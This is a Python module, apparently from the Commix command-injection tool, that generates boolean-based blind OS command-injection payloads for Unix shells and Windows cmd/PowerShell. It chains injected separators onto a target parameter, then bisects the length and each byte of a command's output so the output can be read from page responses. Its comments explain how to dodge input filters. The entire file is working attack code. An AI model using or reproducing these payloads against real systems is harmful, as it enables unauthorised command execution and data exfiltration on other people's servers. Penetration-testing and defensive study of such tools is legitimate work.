#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

from src.utils import settings
from src.core.controller import checks
from src.core.techniques.time_based import tb_payloads

"""
A test chained onto what the parameter already runs, whose exit status is the whole of the answer.

Nothing is printed and nothing is waited for: the target branches on the status the command left
behind, and the page it renders is read as the yes or the no.
"""
def _test(expression):
  return "[ " + expression + " ]"

"""
The separators a question can be asked with using nothing but themselves.

'&' backgrounds what it chains, so a variable set before the test is gone by the time it runs, and
'||' would need a bare pipe to index the output - a second separator either way. Rather than reach
for one, neither is asked at all: a boundary is only worth reporting if the target was shown to
accept the separator the payload is actually made of.

A pipe is among them, and carries an answer either way one can be read. Off the exit status, by
being left unterminated: a pipeline ending in a test is already a whole command, and the no-operation
that would otherwise close it answers 0 whatever the test said. Printed, by printing the marker
through the pipe itself and taking it from the byte the comparison picks - which needs no 'if', and
so no ';' to put before its 'then'.
"""
SUPPORTED_SEPARATORS = (";", "\n", "&&", "|")

# The same comparison, written the way arithmetic spells it - what a pipe needs, having
# no 'if' to put a test inside of.
_ARITHMETIC = {"-eq": "==", "-le": "<=", "-ge": ">=", "-gt": ">", "-lt": "<", "-ne": "!="}

def _supported(separator):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    return checks.windows_separator(separator) is not None
  # Read through 'unix_separator()' rather than this tuple alone, so CRLF stays excluded here too -
  # its '\r' glues onto the end of whatever precedes it rather than acting as whitespace, which
  # breaks the printed-marker 'if [ ... ]\r\nthen ...\r\nfi' this technique can build (reproduced:
  # both bash and dash read the closing ']\r' as a word '[' does not recognize, on every call,
  # true or false alike).
  return checks.unix_separator(separator) in SUPPORTED_SEPARATORS

"""
The test, written so that the page can carry its answer - with the separator under test and nothing
else.

Where the target branches on the exit status the command left behind, the status is the whole of the
answer and the test is left bare. Where it does not - a page that prints what the command said,
whatever it said - the same test is made to print an unguessable marker, and the page then carries
that marker or it does not. Which of the two is in use is settled per target, by trying the first.
"""
def _decide(separator, expression, arithmetic=None):
  if not settings.BOOLEAN_PRINTED_STATE:
    return _test(expression)
  printing = checks.print_marker(settings.BOOLEAN_MARKER)
  # What follows '&&' runs only where what precedes it succeeded, which is the whole conditional.
  if separator == "&&":
    return _test(expression) + separator + printing
  if separator in (";", settings.END_LINE.LF):
    return "if " + _test(expression) + separator + "then " + printing + separator + "fi"
  if separator == settings.PIPE_SEPARATOR and arithmetic:
    return _printed_through_pipe(arithmetic)
  return ""

"""
The marker printed down the pipe the payload is already proving, or nothing printed at all.

Nothing is chained to say which: the marker is written out whole and then taken from the byte the
comparison itself picks - its first where the answer is yes, and one past its last where the answer
is no, which leaves nothing to take. 'head -c 0' would say the same thing and is not portable: it
is a count some builds refuse outright.
"""
def _printed_through_pipe(arithmetic):
  marker = settings.BOOLEAN_MARKER
  return (checks.print_value(marker) + settings.PIPE_SEPARATOR + "tail -c +$(( (" + arithmetic +
          ") ? 1 : " + str(len(marker) + 1) + " ))")

"""
The output measured and indexed down the pipe itself, where no variable survives to hold it.

A pipe runs each side in a shell of its own, so a variable set on the left is gone by the time the
right reads it - what the other separators keep in one is read here as it is needed. The byte is
counted rather than read as a character, so a build whose 'printf' signs it answers the same.
"""
def _piped_length(word):
  return "$(" + checks.print_value("\"" + word + "\"") + settings.PIPE_SEPARATOR + "wc -c)"

# The reading the time-based technique already takes, asked for there rather than written out
# again here: the two spellings of it drifted apart once, one of them keeping a 'printf' the run
# had stopped using.
def _piped_ordinal(word, num_of_chars):
  return tb_payloads._ordinal_expr(word, num_of_chars)

"""
The command's output held in a variable, and cut down to the byte being asked about.

Written with the separator under test and nothing else. A pipe here would ask the target for a
character it was never shown to accept, and a boundary reported as one separator would in truth
have needed two.
"""
def _var_chain(separator, word, qmarks):
  """
  Assigned without quotes of its own, and stripped with them.

  An assignment is not field-split, so quoting what it is given changes nothing about the value it
  holds - spaces, runs of spaces, a '*' and a newline all survive either way - and a '"' a filter
  strips is one the payload need not have carried. The pattern below is the exception: unquoted,
  the tail it takes off is read as a pattern rather than as the text it is, and a value carrying a
  '*' loses more than the one character this is meant to leave behind.
  """
  var = settings.RANDOM_VAR_GENERATOR
  return (var + "=" + word + separator +
          var + "=\"${" + var + "#" + qmarks + "}\"" + separator +
          var + "=\"${" + var + "%\"${" + var + "#?}\"}\"" + separator)

"""
A question whose answer is known, for telling a target that answers at all from one that does not.
"""
def condition_check(separator, holds=True):
  if not _supported(separator):
    return ""
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    return checks.windows_boolean_probe(chain, "echo 1", "EQU", "1" if holds else "2")
  known = "1" if holds else "2"
  payload = separator + _decide(separator, "1 -eq " + known, arithmetic="1==" + known)
  return checks.terminate_payload(payload, separator, keep_output=separator == settings.PIPE_SEPARATOR)

"""
The decision payload, which asks the target to print something unguessable and measure it.

A question with a constant answer would be answered by any page that happens to differ between two
requests. This one cannot be: the tag is made fresh for the run, and only a target that actually ran
the command knows how long what it printed is.
"""
def decision(separator, TAG, output_length, holds=True):
  if not _supported(separator):
    return ""
  expected = str(output_length if holds else output_length + 1)
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    # The target has to print the tag and measure it, so a page that repeats what it was given
    # cannot answer for one that ran the command.
    return checks.windows_boolean_probe(chain,
      "powershell.exe -InputFormat none write " +
      checks.windows_output_bytes(checks.windows_output_text("echo " + TAG)) + ".length",
      "EQU", expected)
  word = tb_payloads._output_word(checks.print_marker(TAG))
  var = settings.RANDOM_VAR_GENERATOR
  if separator == settings.PIPE_SEPARATOR:
    measured = _piped_length(word)
    payload = separator + _decide(separator, measured + settings.SINGLE_WHITESPACE + "-eq" +
                                  settings.SINGLE_WHITESPACE + expected,
                                  arithmetic=measured + "==" + expected)
  else:
    payload = (separator + var + "=" + word + separator +
               _decide(separator, "${#" + var + "}" + settings.SINGLE_WHITESPACE + "-eq" + settings.SINGLE_WHITESPACE + expected))
  return checks.terminate_payload(payload, separator, keep_output=separator == settings.PIPE_SEPARATOR)

"""
How many bytes a Windows command printed, worked out on the target, and the cmd.exe comparison that
stands for each of the operators a length is asked with.
"""
def windows_length(cmd):
  return ("powershell.exe -InputFormat none write " +
          checks.windows_output_bytes(checks.windows_output_text(cmd)) + ".length")

def windows_operator(operator):
  return {"-eq": "EQU", "-ge": "GEQ", "-le": "LEQ", "-ne": "NEQ"}.get(operator, "EQU")

"""
How many bytes the command's output is, asked as a comparison so that it can be bisected.

Built with the separator under test and nothing else. Where that separator cannot carry the answer
on its own, nothing is sent at all - a payload that reached for a second separator would report a
boundary the target was never shown to accept.
"""
def get_length(separator, cmd, candidate_length, operator="-eq"):
  settings.USER_APPLIED_CMD = cmd
  word = tb_payloads._output_word(cmd)
  var = settings.RANDOM_VAR_GENERATOR
  compare = _decide(separator, "${#" + var + "}" + settings.SINGLE_WHITESPACE + operator + settings.SINGLE_WHITESPACE + str(candidate_length))

  if not _supported(separator):
    return ""
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    return checks.windows_boolean_probe(chain, windows_length(cmd), windows_operator(operator), candidate_length)
  if separator == settings.PIPE_SEPARATOR:
    measured = _piped_length(word)
    payload = separator + _decide(separator, measured + settings.SINGLE_WHITESPACE + operator +
                                  settings.SINGLE_WHITESPACE + str(candidate_length),
                                  arithmetic=measured + _ARITHMETIC[operator] + str(candidate_length))
  else:
    # Counted in bytes, as the reading beside it indexes - exported, since a rewrite can move the counting into a command of its own.
    payload = separator + settings.BYTE_LOCALE_EXPORTED + separator + var + "=" + word + separator + compare
  return checks.terminate_payload(payload, separator, keep_output=separator == settings.PIPE_SEPARATOR)

"""
Whether the ordinal of the output's Nth byte is at or above this one, which is what bisects it.
"""
"""
The characters a question covers: every one the pool holds up to this ordinal, or the one itself.
"""
def _asked_about(position, ascii_char, operator):
  pool = checks.generate_char_pool(position)
  if operator == "-eq":
    return [ascii_char] if ascii_char in pool else []
  # The comparison reads "[ candidate -le byte ]", so '-le' is the byte at or above the candidate.
  return [ordinal for ordinal in pool if ordinal <= ascii_char] if operator == "-ge" \
         else [ordinal for ordinal in pool if ordinal >= ascii_char]

def get_char(separator, cmd, num_of_chars, ascii_char, operator="-le"):
  settings.USER_APPLIED_CMD = cmd
  word = tb_payloads._output_word(cmd)
  qmarks = "?" * (num_of_chars - 1)
  var = settings.RANDOM_VAR_GENERATOR
  var_ordinal = checks.byte_ordinal("${" + var + "}")
  compare = lambda expression, op: _decide(separator, str(ascii_char) + settings.SINGLE_WHITESPACE + op + settings.SINGLE_WHITESPACE + expression)

  if not _supported(separator):
    return ""
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    # The ordinal is worked out on the target: cmd.exe compares strings by locale collation, so only
    # a number can be binary searched.
    return checks.windows_boolean_probe(chain,
      "powershell.exe -InputFormat none write ([int](" +
      checks.windows_output_bytes(checks.windows_output_text(cmd)) +
      "[" + str(num_of_chars - 1) + "]))",
      {"-le": "GEQ", "-ne": "NEQ"}.get(operator, "EQU"), ascii_char)
  if settings.ORDINAL_THROUGH_OD:
    ordinal = tb_payloads._ordinal_od_expr(cmd, num_of_chars)
    payload = separator + _decide(separator, str(ascii_char) + settings.SINGLE_WHITESPACE + operator + settings.SINGLE_WHITESPACE + ordinal,
                                  arithmetic=str(ascii_char) + _ARITHMETIC[operator] + ordinal)
  elif separator == settings.PIPE_SEPARATOR:
    """
    Asked as one match where the printer the run settled on cannot read an ordinal.

    A pipe keeps no variable to hold the output, so the reading is a single expression - and this
    one names no printer, opens no second pipe and writes no '-', which is what lets it stand where
    the byte's ordinal cannot be read and where a '-' is being kept out at the same time.
    """
    matched, expected = (checks.byte_in_class(word, num_of_chars, _asked_about(num_of_chars, ascii_char, operator))
                         if checks.ordinal_unavailable() else (None, None))
    if matched:
      payload = separator + _decide(separator, matched + settings.SINGLE_WHITESPACE + "=" +
                                    settings.SINGLE_WHITESPACE + expected,
                                    arithmetic=matched + "==" + expected)
    else:
      piped = _piped_ordinal(word, num_of_chars)
      payload = separator + _decide(separator, str(ascii_char) + settings.SINGLE_WHITESPACE + operator +
                                    settings.SINGLE_WHITESPACE + piped,
                                    arithmetic=str(ascii_char) + _ARITHMETIC[operator] + piped)
  else:
    """
    Asked of the character rather than of its ordinal, where the run has traded 'printf' away.

    An ordinal is what 'printf' is for, and a target refusing it by name answers a reading that
    needs it exactly as it answers a parameter that was never injectable. The same question is put
    to 'expr', which answers which of two strings sorts first - under the byte locale, which byte
    comes first. The character it is compared against is written out, so only a printable one can be
    asked about: the pool is held to those for as long as this is how the asking is done.
    """
    collated = checks.byte_collation("${" + var + "}", ascii_char, operator) if checks.ordinal_unavailable() else None
    read_as = (collated + settings.SINGLE_WHITESPACE + "=" + settings.SINGLE_WHITESPACE + "1") if collated \
              else str(ascii_char) + settings.SINGLE_WHITESPACE + operator + settings.SINGLE_WHITESPACE + var_ordinal
    # Sliced in bytes, as the length beside it counts - exported, since a rewrite can move the counting into a command of its own.
    payload = separator + settings.BYTE_LOCALE_EXPORTED + separator + _var_chain(separator, word, qmarks) + _decide(separator, read_as)
  return checks.terminate_payload(payload, separator, keep_output=separator == settings.PIPE_SEPARATOR)

# eof
